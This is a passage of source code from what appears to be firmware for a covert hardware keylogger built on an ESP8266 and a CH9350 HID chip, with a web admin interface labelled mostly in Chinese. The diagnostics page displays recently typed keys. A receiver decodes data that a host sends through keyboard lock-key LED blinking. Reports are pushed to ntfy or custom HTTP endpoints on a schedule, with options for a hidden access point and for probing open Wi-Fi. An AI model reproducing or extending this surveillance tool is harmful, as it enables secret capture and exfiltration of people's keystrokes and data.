    response->print("'><div class='button-row'><button type='submit' data-i18n='reboot'></button><a class='button secondary' href='/' data-i18n='cancel'></a></div></form></section>");
    printPageEnd(response);
    request->send(response);
  });
  webServer.on("/reboot", HTTP_POST, [](AsyncWebServerRequest *request){
    if (!requireAuth(request) || !requireCsrf(request)) return;
    sendMessagePage(request, "reboot", "rebooting_message", "back_index", "/");
    rebootFlag = true;
  });

  webServer.on("/syncTime", HTTP_POST, [](AsyncWebServerRequest *request){
    if (!requireAuth(request) || !requireCsrf(request)) return;
    ntpSynced = false;
    ntpConfigured = false;
    sendMessagePage(request, "sync_time", "rebooting_message", "back_index", "/");
  });

  // Handle OTA update. CSRF is in the query string so it is available to
  // both the multipart upload callback and the final response callback.
  webServer.on("/update", HTTP_POST, [](AsyncWebServerRequest *request){
    if (!requireAuth(request) || !requireCsrf(request)) return;
    AsyncResponseStream *response = request->beginResponseStream("text/html; charset=utf-8");
    printPageStart(response, "firmware");
    if (otaSuccess && otaLastError == UPDATE_ERROR_OK) {
      response->print("<meta http-equiv='refresh' content='10;url=/'>");
      response->print("<section class='panel' style='text-align:center;padding:36px 20px'>"
                      "<div style='font-size:56px;line-height:1'>&#9989;</div>"
                      "<h2 style='margin:16px 0 8px;color:var(--accent)' data-i18n='update_success'></h2><p>");
      response->printf("文件大小：%u 字节", (unsigned)otaUploaded);
      response->print("</p><p style='font-family:monospace;overflow-wrap:anywhere'>SHA-256：");
      response->print(otaSha256);
      response->print("</p><p class='hint'>上传前构建：");
      response->print(Version);
      response->print(" / ");
      response->print(BuildID);
      response->print("</p><p class='hint' data-i18n='rebooting_wait'></p></section>");
      rebootFlag = true;
    } else {
      response->print("<section class='panel' style='text-align:center;padding:36px 20px'>"
                      "<div style='font-size:56px;line-height:1'>&#10060;</div>"
                      "<h2 style='margin:16px 0 8px;color:var(--danger)' data-i18n='update_failed'></h2><p class='hint'>");
      response->printf("<span data-i18n='error_code'></span>: %u &nbsp;|&nbsp; <span data-i18n='uploaded_bytes'></span>: %u bytes &nbsp;|&nbsp; <span data-i18n='max_payload'></span>: %u bytes",
                       otaLastError, (unsigned)otaUploaded, (unsigned)otaMaxPayload);
      response->print("</p><p style='font-family:monospace;overflow-wrap:anywhere'>SHA-256：");
      response->print(otaSha256);
      response->print("</p><div class='button-row' style='margin-top:18px'>"
                      "<button type='button' onclick=\"location.href='/settings'\" data-i18n='back'></button>"
                      "</div></section>");
    }
    printPageEnd(response);
    request->send(response);
  }, [](AsyncWebServerRequest *request, String filename, size_t index, uint8_t *data, size_t len, bool final){
    if (!isAuthenticated(request) || !secureTextEquals(request->arg("csrf"), webCsrfToken)) return;
    static br_sha256_context shaCtx;
    if(!index){
      otaSuccess = false;
      otaInProgress = true;
      otaLastError = UPDATE_ERROR_OK;
      otaWritten = 0;
      otaUploaded = 0;
      strcpy(otaSha256, "--");
      br_sha256_init(&shaCtx);
      otaMaxPayload = (ESP.getFreeSketchSpace() - 0x1000) & 0xFFFFF000;
      if (!Update.begin(otaMaxPayload)) {
        otaLastError = Update.getError();
        otaInProgress = false;
        return;
      }
      Update.runAsync(true);
    }

    if (Update.hasError() || !Update.isRunning()) {
      otaLastError = Update.getError();
      otaInProgress = false;
      return;
    }
    br_sha256_update(&shaCtx, data, len);
    size_t written = Update.write(data, len);
    otaWritten += written;
    otaUploaded = index + len;
    if (written != len) {
      otaLastError = Update.getError();
      otaInProgress = false;
      return;
    }

    if(final){
      uint8_t digest[32];
      br_sha256_out(&shaCtx, digest);
      static const char hex[] = "0123456789abcdef";
      for (uint8_t i = 0; i < 32; i++) {
        otaSha256[i * 2] = hex[digest[i] >> 4];
        otaSha256[i * 2 + 1] = hex[digest[i] & 15];
      }
      otaSha256[64] = '\0';
      if (Update.end(true)) {
        otaSuccess = true;
        otaLastError = UPDATE_ERROR_OK;
      } else {
        otaSuccess = false;
        otaLastError = Update.getError();
      }
      otaInProgress = false;
    }
  });

  webServer.on("/diag", HTTP_GET, [](AsyncWebServerRequest *request){
    if (!requireAuth(request)) return;
    AsyncResponseStream *response = request->beginResponseStream("text/html; charset=utf-8");
    response->addHeader("Cache-Control", "no-store");
    printPageStart(response, "diagnostics");
    response->print("<meta http-equiv='refresh' content='2'>");

    unsigned long uptimeSec = millis() / 1000;
    unsigned long days = uptimeSec / 86400;
    unsigned long hours = (uptimeSec / 3600) % 24;
    unsigned long minutes = (uptimeSec / 60) % 60;
    unsigned long seconds = uptimeSec % 60;
    response->print("<section class='panel'><h2>系统状态</h2><div class='status-list'>");
    response->print("<div class='status-item'><div class='status-label'>启动原因</div><div class='status-value'>");
    response->print(htmlEscape(ESP.getResetReason()));
    response->print("</div></div><div class='status-item'><div class='status-label'>运行时间</div><div class='status-value'>");
    response->printf("%lu 天 %02lu:%02lu:%02lu", days, hours, minutes, seconds);
    response->print("</div></div><div class='status-item'><div class='status-label'>空闲堆内存 / 最大连续块</div><div class='status-value'>");
    response->printf("%u / %u 字节", (unsigned)ESP.getFreeHeap(), (unsigned)ESP.getMaxFreeBlockSize());
    response->print("</div></div><div class='status-item'><div class='status-label'>Flash（实际 / 配置）</div><div class='status-value'>");
    response->printf("%u / %u 字节", (unsigned)ESP.getFlashChipRealSize(), (unsigned)ESP.getFlashChipSize());
    response->print("</div></div><div class='status-item'><div class='status-label'>程序大小 / 可用 OTA 空间</div><div class='status-value'>");
    response->printf("%u / %u 字节", (unsigned)ESP.getSketchSize(), (unsigned)ESP.getFreeSketchSpace());
    response->print("</div></div></div></section>");

    response->print("<section class='panel'><h2>健康告警</h2><p style='color:");
    response->print(healthActiveMask ? "var(--danger)" : "var(--accent)");
    response->print("'>");
    response->print(htmlEscape(healthAlertText));
    response->print("</p><p class='hint'>告警在网页持续显示；已配置推送时，每类故障在恢复前最多主动告警一次。</p>");
    response->printf("<p class='hint'>推送位置：槽位 %u，偏移 %u；连续失败 %u 次；退避 5 秒至 5 分钟。</p>",
                     (unsigned)pushSlot, (unsigned)pushOffset, (unsigned)pushFailureCount);
    response->print("</section>");

    auto printAge = [&](unsigned long at) {
      if (at == 0) {
        response->print("无数据");
      } else {
        unsigned long age = (millis() - at) / 1000;
        response->printf("%lu 秒前%s", age, age <= 3 ? "（在线）" : "（超时）");
      }
    };
    response->print("<section class='panel'><h2>串口与 HID</h2><div class='status-list'>");
    response->print("<div class='status-item'><div class='status-label'>上行最后字节</div><div class='status-value'>");
    printAge(lastSerialByteAt);
    response->print("</div></div><div class='status-item'><div class='status-label'>下行最后字节</div><div class='status-value'>");
    printAge(lastLedByteAt);
    response->print("</div></div><div class='status-item'><div class='status-label'>有效 HID / 无效 HID / 校验错误</div><div class='status-value'>");
    response->printf("%lu / %lu / %lu", (unsigned long)acceptedHidFrames, parserMain.droppedHidFrames, parserMain.droppedChecksumFrames);
    response->print("</div></div><div class='status-item'><div class='status-label'>最近有效 HID 时间</div><div class='status-value'>");
    printAge(lastHidFrameAt);
    response->print("</div></div></div></section>");

    String modifiers;
    static const char* modNames[8] = {"LCtrl", "LShift", "LAlt", "LWin", "RCtrl", "RShift", "RAlt", "RWin"};
    for (uint8_t i = 0; i < 8; i++) {
      if (CH9350HidData[0] & (1 << i)) {
        if (modifiers.length() > 0) modifiers += " + ";
        modifiers += modNames[i];
      }
    }
    if (modifiers.length() == 0) modifiers = "无";
    response->print("<section class='panel'><h2>最近键盘状态</h2><div class='status-list'>");
    response->print("<div class='status-item'><div class='status-label'>当前修饰键</div><div class='status-value'>");
    response->print(htmlEscape(modifiers));
    response->print("</div></div><div class='status-item'><div class='status-label'>当前 HID 报文</div><div class='status-value' style='font-family:monospace'>");
    response->print(lastHidHex);
    response->print("</div></div><div class='status-item'><div class='status-label'>最近按键内容 / 时间</div><div class='status-value'>");
    response->print(htmlEscape(String(lastKeyText)));
    response->print(" / ");
    printAge(lastKeyEventAt);
#if LED_RX_ENABLE
    response->print("</div></div><div class='status-item'><div class='status-label'>LED 成功帧 / CRC / 长度 / 干扰 / 超时</div><div class='status-value'>");
    response->printf("%lu / %lu / %lu / %lu / %lu", ledRxFramesOk, ledRxCrcErr, ledRxLenErr, ledRxJamErr, ledRxTimeouts);
#endif
    response->print("</div></div></div></section>");

    response->print("<section class='panel'><h2>最近原始帧（仅 RAM）</h2><div style='overflow-x:auto'><table style='width:100%;border-collapse:collapse;font-family:monospace;font-size:12px'>");
    bool anyFrame = false;
    for (uint8_t n = 0; n < DIAG_FRAME_COUNT; n++) {
      uint8_t idx = (diagFrameHead + DIAG_FRAME_COUNT - 1 - n) % DIAG_FRAME_COUNT;
      const DiagFrame& frame = diagFrames[idx];
      if (frame.len == 0) continue;
      anyFrame = true;
      response->print("<tr><td style='padding:5px;border-bottom:1px solid var(--line);white-space:nowrap'>");
      response->printf("%lus %s", frame.at / 1000, frame.downlink ? "下行" : "上行");
      response->print("</td><td style='padding:5px;border-bottom:1px solid var(--line)'>");
      for (uint8_t i = 0; i < frame.len; i++) response->printf("%02X ", frame.data[i]);
      response->print("</td></tr>");
    }
    response->print("</table></div>");
    if (!anyFrame) response->print("<p class='hint'>尚未收到 CH9350 数据帧。</p>");
    response->print("<p class='hint'>页面每 2 秒自动刷新；最多保留最近 12 帧，不写 Flash。</p><div class='button-row'><a class='button secondary' href='/' data-i18n='back_index'></a></div></section>");
    printPageEnd(response);
    request->send(response);
  });

#if LED_RX_ENABLE
  // ── LED 下行接收页面 ─────────────────────────────────────────────
  webServer.on("/ledrx", HTTP_GET, [](AsyncWebServerRequest *request){
    if (!requireAuth(request)) return;
    AsyncResponseStream *response = request->beginResponseStream("text/html; charset=utf-8");
    response->addHeader("Cache-Control", "no-store");
    printPageStart(response, "led_rx");
    response->print("<meta http-equiv='refresh' content='5'>");
    // 顶部状态行：解码器状态、锁定键、各计数器（C++ 直接生成中文）
    response->print("<section class='panel'><div class='status-list'>");
    response->print("<div class='status-item'><div class='status-label'>解码器状态</div><div class='status-value'>");
    response->print(ledRxStateText());
    response->print("</div></div>");
    response->print("<div class='status-item'><div class='status-label'>锁定键状态</div><div class='status-value'>");
    response->print(ledRxLockKeyText());
    response->print("</div></div>");
    response->print("<div class='status-item'><div class='status-label'>工作模式</div><div class='status-value'>");
    response->print(cfg.led_rx_record == "1" ? "记录并展示数据帧" : "仅同步三灯（不保存数据帧）");
    response->print("</div></div><div class='status-item'><div class='status-label'>最近完整帧</div><div class='status-value'>");
    if (lastLedFrameAt == 0) response->print("尚无");
    else {
      response->print(htmlEscape(String(lastLedFrameTimestamp)));
      response->printf("（%lu 秒前）", (millis() - lastLedFrameAt) / 1000);
    }
    response->print("</div></div><div class='status-item'><div class='status-label'>解码成功率</div><div class='status-value'>");
    uint32_t attempts = ledRxFramesOk + ledRxCrcErr + ledRxLenErr + ledRxJamErr + ledRxTimeouts;
    uint32_t rate100 = attempts ? (uint32_t)(((uint64_t)ledRxFramesOk * 10000ULL) / attempts) : 0;
    response->printf("%lu.%02lu%%（%lu / %lu）", (unsigned long)(rate100 / 100),
                     (unsigned long)(rate100 % 100), ledRxFramesOk, (unsigned long)attempts);
    response->print("</div></div>");
    response->print("<div class='status-item'><div class='status-label'>成功帧数</div><div class='status-value'>");
    response->print((unsigned long)ledRxFramesOk);
    response->print("</div></div>");
    response->print("<div class='status-item'><div class='status-label'>CRC/结束字节错误</div><div class='status-value'>");
    response->print((unsigned long)ledRxCrcErr);
    response->print("</div></div>");
    response->print("<div class='status-item'><div class='status-label'>长度非法</div><div class='status-value'>");
    response->print((unsigned long)ledRxLenErr);
    response->print("</div></div>");
    response->print("<div class='status-item'><div class='status-label'>干扰符号</div><div class='status-value'>");
    response->print((unsigned long)ledRxJamErr);
    response->print("</div></div>");
    response->print("<div class='status-item'><div class='status-label'>超时数</div><div class='status-value'>");
    response->print((unsigned long)ledRxTimeouts);
    response->print("</div></div>");
    response->print("</div></section>");
    response->print("<section class='panel'><div style='overflow-x:auto'>"
                    "<table style='width:100%;border-collapse:collapse;font-family:monospace;font-size:12px'>"
                    "<tr><th style='text-align:left;padding:6px'>时间 / 序号</th><th style='text-align:left;padding:6px'>HEX</th><th style='text-align:left;padding:6px'>ASCII</th></tr>");
    bool any = false;
    File f = LittleFS.open(LED_RX_LOG_PATH, "r");
    if (f) {
      while (f.available()) {
        String line = f.readStringUntil('\n');
        if (line.endsWith("\r")) line.remove(line.length() - 1);
        if (line.length() == 0) continue;
        any = true;
        int hexPos = line.indexOf("HEX=");
        int asciiPos = line.indexOf(" ASCII=");
        String meta = hexPos > 0 ? line.substring(0, hexPos) : line;
        String hex = hexPos >= 0 ? line.substring(hexPos + 4, asciiPos > hexPos ? asciiPos : line.length()) : "";
        String ascii = asciiPos >= 0 ? line.substring(asciiPos + 7) : "";
        response->print("<tr><td style='padding:5px;border-bottom:1px solid var(--line);white-space:nowrap'>");
        response->print(htmlEscape(meta));
        response->print("</td><td style='padding:5px;border-bottom:1px solid var(--line);word-break:break-all'>");
        response->print(htmlEscape(hex));
        response->print("</td><td style='padding:5px;border-bottom:1px solid var(--line);word-break:break-all'>");
        response->print(htmlEscape(ascii));
        response->print("</td></tr>");
      }
      f.close();
    }
    response->print("</table></div>");
    if (!any) response->print("<p class='hint' data-i18n='led_rx_empty'></p>");
    response->print("<p class='hint'>页面每 5 秒自动刷新。</p><div class='button-row' style='margin-top:14px'>"
                    "<a class='button secondary' href='/ledrx.txt'>下载接收记录</a>"
                    "<a class='button danger' href='/clearConfirm?target=led' data-i18n='led_rx_clear'></a>"
                    "<button class='secondary' type='button' onclick=\"location.href='/'\" data-i18n='back_index'></button>"
                    "</div></section>");
    printPageEnd(response);
    request->send(response);
  });
  webServer.on("/ledrxClear", HTTP_POST, [](AsyncWebServerRequest *request){
    if (!requireAuth(request) || !requireCsrf(request)) return;
    if (LittleFS.exists(LED_RX_LOG_PATH)) LittleFS.remove(LED_RX_LOG_PATH);
    ledRxPushPending = false;
    ledRxPushText = "";  // 序号文件保留
    sendMessagePage(request, "led_rx", "cleared_message", "back", "/ledrx");
  });
#endif // LED_RX_ENABLE

  webServer.begin();
  dnsServer.start(53, "*", IPAddr); // Parse all DNS requests to here, used for Captive Portal
}

String formatKBytes(size_t bytes) {
  unsigned long whole = bytes / 1024UL;
  unsigned long frac = ((bytes % 1024UL) * 100UL + 512UL) / 1024UL;
  if (frac >= 100UL) {
    whole++;
    frac -= 100UL;
  }
  char temp[24];
  snprintf(temp, sizeof(temp), "%lu.%02lu KB", whole, frac);
  return String(temp);
}

// ----- HTML escape for XSS prevention -----
static String htmlEscape(const String& s) {
  String out;
  out.reserve(s.length() + 16);
  for (size_t i = 0; i < s.length(); i++) {
    char c = s[i];
    switch (c) {
      case '&':  out += "&amp;"; break;
      case '<':  out += "&lt;"; break;
      case '>':  out += "&gt;"; break;
      case '"':  out += "&quot;"; break;
      case '\'': out += "&#39;"; break;
      default:   out += c; break;
    }
  }
  return out;
}

// ----- Validate Wi-Fi / general settings -----
static String validateWifiSettings(AsyncWebServerRequest* request) {
  String ap_ssid = request->arg("AP_SSID");
  ap_ssid.trim();
  if (ap_ssid.length() == 0 || ap_ssid.length() > 32)
    return "AP SSID must be 1-32 characters";

  String ap_pass = request->arg("AP_password");
  ap_pass.trim();
  if (ap_pass.length() < 8 || ap_pass.length() > 63)
    return "AP Password must be 8-63 characters";

  int apChannel = atoi(request->arg("AP_channel").c_str());
  if (apChannel < 1 || apChannel > 13)
    return "AP channel must be between 1 and 13";

  const char* ssidNames[3] = {"STA_SSID", "STA_SSID_2", "STA_SSID_3"};
  const char* passNames[3] = {"STA_password", "STA_password_2", "STA_password_3"};
  for (uint8_t slot = 0; slot < 3; slot++) {
    String ssid = request->arg(ssidNames[slot]);
    String pass = request->arg(passNames[slot]);
    ssid.trim();
    pass.trim();
    if (ssid.length() > 32) return "STA SSID must not exceed 32 characters";
    if (ssid.length() > 0 && ((pass.length() > 0 && pass.length() < 8) || pass.length() > 63))
      return "STA password must be empty (open network) or 8-63 characters";
  }

  if (request->arg("sta_dhcp") == "0") {
    IPAddress ip, gateway, mask, dns;
    if (!ip.fromString(request->arg("sta_ip")) || ip == 0U)
      return "Static IP address is invalid";
    if (!gateway.fromString(request->arg("sta_gateway")) || gateway == 0U)
      return "Gateway address is invalid";
    if (!mask.fromString(request->arg("sta_subnet")) || mask == 0U)
      return "Subnet mask is invalid";
    if (request->arg("sta_dns").length() > 0 && !dns.fromString(request->arg("sta_dns")))
      return "DNS address is invalid";
  }

  String tz_val = request->arg("tz_offset");
  tz_val.trim();
  if (tz_val.length() == 0) tz_val = "0";
  long tz = atol(tz_val.c_str());
  if (tz < -12 || tz > 14)
    return "Timezone offset must be between -12 and +14";

  String web_pass = request->arg("web_password");
  web_pass.trim();
  if (web_pass.length() > 0 && web_pass.length() < 4)
    return "Web password must be at least 4 characters (or empty to disable)";
  if (web_pass.length() > 64)
    return "Web password must not exceed 64 characters";

  return "";
}

// ----- Validate push settings -----
static String validatePushSettings(AsyncWebServerRequest* request) {
  String push_mode = request->arg("push_mode");
  push_mode.trim();
  if (push_mode != "0" && push_mode != "1" && push_mode != "2")
    push_mode = "0";

  String ntfy_topic = request->arg("ntfy_topic");
  ntfy_topic.trim();
  if (push_mode == "1" && ntfy_topic.length() == 0)
    return "ntfy Topic is required when push mode is ntfy.sh";
  if (ntfy_topic.length() > 128)
    return "ntfy Topic must not exceed 128 characters";

  String ntfy_server = request->arg("ntfy_server");
  ntfy_server.trim();
  if (push_mode == "1") {
    if (ntfy_server.length() == 0) ntfy_server = "http://ntfy.sh";
    if (!ntfy_server.startsWith("http://") && !ntfy_server.startsWith("https://"))
      return "ntfy Server must start with http:// (https is auto-converted to http)";
    if (ntfy_server.length() > 128)
      return "ntfy Server URL must not exceed 128 characters";
  }

  String push_url = request->arg("push_url");
  push_url.trim();
  if (push_mode == "2" && push_url.length() == 0)
    return "HTTP URL is required when push mode is Custom HTTP";
  if (push_url.length() > 0 &&
      !push_url.startsWith("http://") && !push_url.startsWith("https://"))
    return "HTTP URL must start with http:// or https://";
  if (push_url.length() > 256)
    return "HTTP URL must not exceed 256 characters";

  String push_token = request->arg("push_token");
  push_token.trim();
  if (push_token.length() > 256)
    return "Bearer Token must not exceed 256 characters";

  String push_key = request->arg("push_key");
  push_key.trim();
  if (push_key.length() > 0) {
    if (push_key.length() != 32)
      return "AES Key must be exactly 32 hex characters (128 bits)";
    for (size_t i = 0; i < 32; i++) {
      char c = push_key[i];
      if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')))
        return "AES Key must contain only hex characters 0-9, a-f";
    }
  }

  String wifi_probe_val = request->arg("wifi_probe");
  wifi_probe_val.trim();
  if (wifi_probe_val != "0" && wifi_probe_val != "1")
    return "Open-WiFi probe must be 0 or 1";

  String push_boot_val = request->arg("push_boot");
  push_boot_val.trim();
  if (push_boot_val != "0" && push_boot_val != "1")
    return "Boot push must be 0 or 1";

  String push_interval_val = request->arg("push_interval");
  push_interval_val.trim();
  if (push_interval_val.length() == 0) push_interval_val = "0";
  long intervalInt = atol(push_interval_val.c_str());
  if (intervalInt != 0 && (intervalInt < 10 || intervalInt > 71580))
    return "Push interval must be 0 (disabled) or 10-71580 minutes";

  return "";
}





int storageUsedPercent() {
  // Cache for 500 ms so successive template variable expansions in a single
  // page render (STORAGE_USED_PERCENT + STORAGE_USED_PERCENT_TEXT) always
  // return the same value.
  static unsigned long lastAt = 0;
  static int lastPct = 0;
  unsigned long now = millis();
  if (lastAt == 0 || (now - lastAt) > 500) {
    LittleFS.info(fsInfo);
    lastAt = now;
    if (fsInfo.totalBytes == 0) { lastPct = 0; return 0; }
    int pct = (int)((fsInfo.usedBytes * 100UL) / fsInfo.totalBytes);
    if (pct < 0)   pct = 0;
    if (pct > 100) pct = 100;
    lastPct = pct;
  }
  return lastPct;
}

String retrySuffix() {
  if ((long)(millis() - nextPushAttemptAt) >= 0) return "";
  unsigned long secondsLeft = (nextPushAttemptAt - millis() + 999) / 1000;
  return "还有 " + String(secondsLeft) + " 秒重试";
}

String pushOutcomeText() {
  if (!push_configured) return "已禁用";
  if (pushLastDeliveryOK) {
    String s = "推送成功";
    if (pushLastWifiSSID.length() > 0) s += "，经由 " + htmlEscape(pushLastWifiSSID);
    return s;
  }
  if (WiFi.status() != WL_CONNECTED) return "失败：STA 已断开";
  if (pushLastFailureReason.length() > 0) {
    String s = "失败：" + htmlEscape(pushLastFailureReason);
    String retry = retrySuffix();
    if (retry.length() > 0) s += " - " + retry;
    return s;
  }
  return pushLastResult;
}

String pushConnectivityText() {
  if (!push_configured) return "推送平台：已禁用";
  if (WiFi.status() != WL_CONNECTED) return "推送平台：等待 STA Wi-Fi";
  if (pushLastDeliveryOK) return "推送平台：可达，经由 " + htmlEscape(pushLastWifiSSID);
  if (pushLastFailureReason.length() > 0) return "推送平台：" + htmlEscape(pushLastFailureReason);
  return "推送平台：尚未测试";
}

String apStatusText() {
  String s = "AP 已开启，";
  s += (cfg.AP_hidssid == "1") ? "SSID 隐藏" : "SSID 可见";
  s += ", ";
  s += WiFi.softAPIP().toString();
  s += "，已连接 ";
  s += String(WiFi.softAPgetStationNum()) + " 台";
  return s;
}

String staStatusText() {
  if (!STA_configured) return "STA 未配置";
  if (WiFi.status() == WL_CONNECTED) {
    return "STA 已连接 " + WiFi.SSID() + "，" + WiFi.localIP().toString() +
           "，优先级 " + String(activeStaSlot + 1);
  }
  return "STA 已断开：" + wifiStatusDetail;
}

String templateProcessor(const String& var) { // Process HTML template strings
  if (var == "SPIFFSUSAGE") {
    LittleFS.info(fsInfo); // refresh on every render
    return formatKBytes(fsInfo.usedBytes) + " / " + formatKBytes(fsInfo.totalBytes);
  }
  if (var == "STORAGE_USED_PERCENT") return String(storageUsedPercent());
  if (var == "STORAGE_USED_PERCENT_TEXT") return String(storageUsedPercent()) + "%";
  if (var == "STORAGEFREE") {
    LittleFS.info(fsInfo);
    size_t freeBytes = fsInfo.totalBytes - fsInfo.usedBytes;
    return "Free " + formatKBytes(freeBytes);
  }
  if (var == "STORAGEUSED") {
    LittleFS.info(fsInfo);
    return formatKBytes(fsInfo.usedBytes) + " / " + formatKBytes(fsInfo.totalBytes);
  }
  if (var == "IPADDRESS") {
    String address;
    address.reserve(48);
    address = "AP ";
    address += WiFi.softAPIP().toString();
    if (WiFi.status() == WL_CONNECTED) {
      address += " / STA ";
      address += WiFi.localIP().toString();
    } else {
      address += " / STA 离线";
    }
    return address;
  }
  if (var == "APSTATUS")        return apStatusText();
  if (var == "STASTATUS")       return staStatusText();
  if (var == "PUSHCONNECTIVITY") return pushConnectivityText();
  if (var == "AP_SSID")         return htmlEscape(cfg.AP_SSID);
  if (var == "AP_password")         return htmlEscape(cfg.AP_password);
  if (var == "AP_CHANNEL")      return htmlEscape(cfg.AP_channel);
  if (var == "SHOWSSID")        return (cfg.AP_hidssid == "1") ? "" : "checked";
  if (var == "HIDSSID")         return (cfg.AP_hidssid == "1") ? "checked" : "";
  if (var == "STA_SSID")        return htmlEscape(settingsPresetSlot == 1 && settingsPresetSSID.length() > 0 ? settingsPresetSSID : cfg.STA_SSID);
  if (var == "STA_password")    return htmlEscape(cfg.STA_password);
  if (var == "STA_SSID_2")      return htmlEscape(settingsPresetSlot == 2 && settingsPresetSSID.length() > 0 ? settingsPresetSSID : cfg.STA_SSID_2);
  if (var == "STA_password_2")  return htmlEscape(cfg.STA_password_2);
  if (var == "STA_SSID_3")      return htmlEscape(settingsPresetSlot == 3 && settingsPresetSSID.length() > 0 ? settingsPresetSSID : cfg.STA_SSID_3);
  if (var == "STA_password_3")  return htmlEscape(cfg.STA_password_3);
  if (var == "STA_DHCP_ON")     return cfg.sta_dhcp == "1" ? "checked" : "";
  if (var == "STA_DHCP_OFF")    return cfg.sta_dhcp == "1" ? "" : "checked";
  if (var == "STA_STATIC_IP")   return htmlEscape(cfg.sta_ip);
  if (var == "STA_GATEWAY")     return htmlEscape(cfg.sta_gateway);
  if (var == "STA_SUBNET")      return htmlEscape(cfg.sta_subnet);
  if (var == "STA_DNS")         return htmlEscape(cfg.sta_dns);
  if (var == "WIFI_DETAIL")     return htmlEscape(wifiStatusDetail);
  if (var == "NTFY_TOPIC")      return htmlEscape(cfg.ntfy_topic);
  if (var == "NTFY_SERVER")         return htmlEscape(cfg.ntfy_server);
  if (var == "PUSH_URL")         return htmlEscape(cfg.push_url);
  if (var == "PUSH_TOKEN")         return htmlEscape(cfg.push_token);
  if (var == "PUSH_KEY") {
    if (applyGeneratedPushDefaults(currentUniqueID())) writeConfigFile();
    return htmlEscape(cfg.push_key);
  }
  if (var == "PUSH_OFF")        return (cfg.push_mode == "0") ? "checked" : "";
  if (var == "PUSH_NTFY")       return (cfg.push_mode == "1") ? "checked" : "";
  if (var == "PUSH_HTTP")       return (cfg.push_mode == "2") ? "checked" : "";
  if (var == "WIFI_PROBE_OFF")  return (cfg.wifi_probe == "1") ? "" : "checked";
  if (var == "WIFI_PROBE_ON")   return (cfg.wifi_probe == "1") ? "checked" : "";
  if (var == "TZ_OFFSET")       return htmlEscape(cfg.tz_offset);
  if (var == "PUSH_BOOT_OFF")   return (cfg.push_boot == "1") ? "" : "checked";
  if (var == "PUSH_BOOT_ON")    return (cfg.push_boot == "1") ? "checked" : "";
  if (var == "PUSH_INTERVAL")   return htmlEscape(cfg.push_interval);
  if (var == "PUSH_HMAC_OFF")   return cfg.push_hmac == "1" ? "" : "checked";
  if (var == "PUSH_HMAC_ON")    return cfg.push_hmac == "1" ? "checked" : "";
  if (var == "HEALTH_ALERTS")   return htmlEscape(healthAlertText);
  if (var == "NTP_SERVER")      return htmlEscape(cfg.ntp_server);
  if (var == "WEB_PASSWORD")    return htmlEscape(cfg.web_password);
  if (var == "CSRF_TOKEN")      return webCsrfToken;
  if (var == "BUILD_ID")        return String(BuildID);
  if (var == "OTA_STATUS")      return "网页登录保护";
  if (var == "SYSTEMTIME") {
    time_t now = time(nullptr);
    if (now < 1577836800UL) return "--";
    time_t local = now + tzOffsetSeconds();
    struct tm t;
    gmtime_r(&local, &t);
    char tz[16]; tzLabel(tz, sizeof(tz));
    char buf[64];
    snprintf(buf, sizeof(buf), "%04d-%02d-%02d %02d:%02d:%02d %s",
             t.tm_year+1900, t.tm_mon+1, t.tm_mday,
             t.tm_hour, t.tm_min, t.tm_sec, tz);
    return String(buf);
  }
  if (var == "NTP_STATUS") return ntpSynced ? "<span data-i18n='ntp_synced'></span>" : "<span data-i18n='ntp_not_synced'></span>";
  if (var == "WIFI_SIGNAL") {
    if (WiFi.status() != WL_CONNECTED) return "STA 离线";
    int rssi = WiFi.RSSI();
    return htmlEscape(WiFi.SSID()) + " (" + String(rssi) + " dBm)";
  }
  if (var == "AP_INFO") {
    String s = htmlEscape(cfg.AP_SSID) + " / " + WiFi.softAPIP().toString();
    s += " / " + String(WiFi.softAPgetStationNum()) + " 台设备";
    return s;
  }
  if (var == "STA_INFO") {
    if (!STA_configured) return "未配置";
    if (WiFi.status() != WL_CONNECTED)
      return htmlEscape(staSlotSSID(wifiReconnectSlot) + " / " + wifiStatusDetail);
    return htmlEscape(WiFi.SSID()) + " / " + WiFi.localIP().toString() + " / " + String(WiFi.RSSI()) + " dBm";
  }
  if (var == "UPTIME") {
    unsigned long s = millis() / 1000;
    unsigned long d = s / 86400; s %= 86400;
    unsigned long h = s / 3600;  s %= 3600;
    unsigned long m = s / 60;    s %= 60;
    char buf[32];
    if (d > 0) snprintf(buf, sizeof(buf), "%lud %luh %lum", d, h, m);
    else if (h > 0) snprintf(buf, sizeof(buf), "%luh %lum %lus", h, m, s);
    else snprintf(buf, sizeof(buf), "%lum %lus", m, s);
    return String(buf);
  }
  if (var == "NEXT_PUSH") {
    if (!push_configured) return "--";
    if (pushPending) return "<span data-i18n='push_boot'></span>...";
    int intervalMin = atoi(cfg.push_interval.c_str());
    if (intervalMin <= 0) return "--";
    unsigned long elapsed = millis() - lastScheduledPushAt;
    unsigned long intervalMs = (unsigned long)intervalMin * 60000UL;
    if (elapsed >= intervalMs) return "0s";
    unsigned long left = (intervalMs - elapsed) / 1000;
    unsigned long lm = left / 60; left %= 60;
    char buf[16];
    if (lm > 0) snprintf(buf, sizeof(buf), "%lum %lus", lm, left);
    else snprintf(buf, sizeof(buf), "%lus", left);
    return String(buf);
  }
  if (var == "AP_CLIENTS") return String(WiFi.softAPgetStationNum());
  if (var == "IPADDRESS_AP") return WiFi.softAPIP().toString();
  if (var == "STA_IP") {
    if (WiFi.status() != WL_CONNECTED) return "离线";
    return WiFi.localIP().toString();
  }
  if (var == "NTFY_FULL_URL") {
    if (cfg.ntfy_topic.length() > 0 && cfg.ntfy_server.length() > 0) {
      String url = cfg.ntfy_server;
      if (!url.endsWith("/")) url += "/";
      url += cfg.ntfy_topic;
      return htmlEscape(url);
    }
    return "";
  }
  if (var == "PUSHSTATUS") {
    if (pushLastDeliveryOK) {
      String s = "<span data-i18n='push_success_to'></span> ";
      String url;
      if (cfg.push_mode == "1" && cfg.ntfy_server.length() > 0 && cfg.ntfy_topic.length() > 0) {
        url = cfg.ntfy_server;
        if (!url.endsWith("/")) url += "/";
        url += cfg.ntfy_topic;
      } else if (cfg.push_mode == "2" && cfg.push_url.length() > 0) {
        url = cfg.push_url;
      }
      if (url.length() > 0 && (url.startsWith("http://") || url.startsWith("https://"))) {
        s += "<a href='" + htmlEscape(url) + "' target='_blank' style='color:inherit;text-decoration:underline'>";
        s += htmlEscape(url) + "</a>";
      } else {
        s += htmlEscape(pushModeName());
      }
      return s;
    }
    return htmlEscape(pushModeName() + ": " + pushOutcomeText());
  }
  if (var == "LED_RX_LAMPS_2")  return (cfg.led_rx_lamps == "2") ? "checked" : "";
